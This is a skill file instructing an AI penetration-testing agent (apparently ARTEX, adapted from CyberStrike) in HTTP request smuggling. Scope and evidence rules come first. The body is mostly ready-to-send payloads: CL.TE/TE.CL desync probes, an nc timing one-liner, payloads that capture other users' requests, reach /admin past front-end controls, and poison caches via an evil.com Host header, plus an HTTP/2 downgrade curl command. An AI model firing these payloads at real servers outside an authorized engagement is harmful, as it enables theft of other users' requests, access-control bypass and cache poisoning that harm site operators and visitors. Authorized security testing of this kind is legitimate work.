---
name: attack-request-smuggling
description: "HTTP request smuggling — CL.TE, TE.CL, TE.TE desync attacks for cache poisoning and auth bypass"
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-request-smuggling`
> (`.cyberstrike/skill/attack-request-smuggling/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`). Source: https://github.com/CyberStrikeus/CyberStrike
> (AGPL-3.0-only; Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; ARTEX operating rules and provenance added; CyberStrike-only
> tool references are rewritten or flagged for review. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests
>   through the task's recording proxy/egress controls; respect the task noise
>   profile, impact budget and approval gates.
> - Use the ARTEX tools actually bound to you (`traffic_search`, `traffic_get`,
>   `diff_identity`, `record_fact`, `record_coverage`, `report_finding`,
>   `bind_finding_traffic`, `insert_assets`, `dnslog`, `Skill`, ...) and binaries
>   present in the executor image. If a tool named below is absent, say so and
>   use the closest bound ARTEX tool instead of inventing one.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded
>   traffic (`traffic_refs` with `baseline` and `proof` roles) and verbatim
>   `evidence_quotes`; `prove_goal` fails closed without verified evidence.
> - Out-of-band testing uses only the operator-configured `dnslog` platform; never
>   public interactsh/request-bin services. Do not run destructive or
>   denial-of-service tests outside the written impact budget.

# HTTP Request Smuggling

## Objective

Exploit disagreements between front-end and back-end servers on request boundary parsing (Content-Length vs Transfer-Encoding) to smuggle a second request.

## Testing Methodology

### Phase 1: Detect Smuggling

**CL.TE (front uses Content-Length, back uses Transfer-Encoding):**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**TE.CL (front uses Transfer-Encoding, back uses Content-Length):**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

### Phase 2: Timing-Based Detection

Send ambiguous request, measure response time:
- If back-end times out waiting for more data → smuggling may be possible

```bash
# CL.TE detection (timeout = vulnerable)
printf 'POST / HTTP/1.1\r\nHost: TARGET\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\nX' | timeout 10 nc TARGET 80
```

### Phase 3: Confirm Smuggling

**CL.TE confirmed:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404-proof HTTP/1.1
X: x
```

If next request to `/` returns 404 or different page, smuggling is confirmed.

### Phase 4: Exploitation

**Capture other user's request:**
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 100
Transfer-Encoding: chunked

0

POST /log HTTP/1.1
Content-Length: 10000
Content-Type: application/x-www-form-urlencoded

data=
```
Next user's request is appended to `data=` parameter.

**Bypass front-end access controls:**
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 50
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: TARGET
X: x
```

**Cache poisoning via smuggling:**
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 100
Transfer-Encoding: chunked

0

GET /static/main.js HTTP/1.1
Host: evil.com
X: x
```

### Phase 5: H2.CL / H2 Smuggling

```bash
# HTTP/2 downgrade smuggling
curl --http2 https://TARGET/ \
  -H "Content-Length: 0" \
  -H "Transfer-Encoding: chunked" \
  -d "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: TARGET\r\n\r\n"
```

## What Constitutes a Finding

| Finding | Severity |
|---------|----------|
| Request smuggling → capture user requests | Critical (P1) |
| Smuggling → admin access bypass | Critical (P1) |
| Smuggling → cache poisoning | Critical (P1) |
| CL.TE or TE.CL desync confirmed | High (P2) |

## Evidence Requirements

- Smuggling variant (CL.TE, TE.CL, TE.TE, H2.CL)
- Proof of desync (wrong response, timing, captured request)
- Impact demonstration (auth bypass, cache poison, request capture)

## References

- [PortSwigger: Request Smuggling](https://portswigger.net/web-security/request-smuggling)
- [James Kettle: HTTP Desync Attacks](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
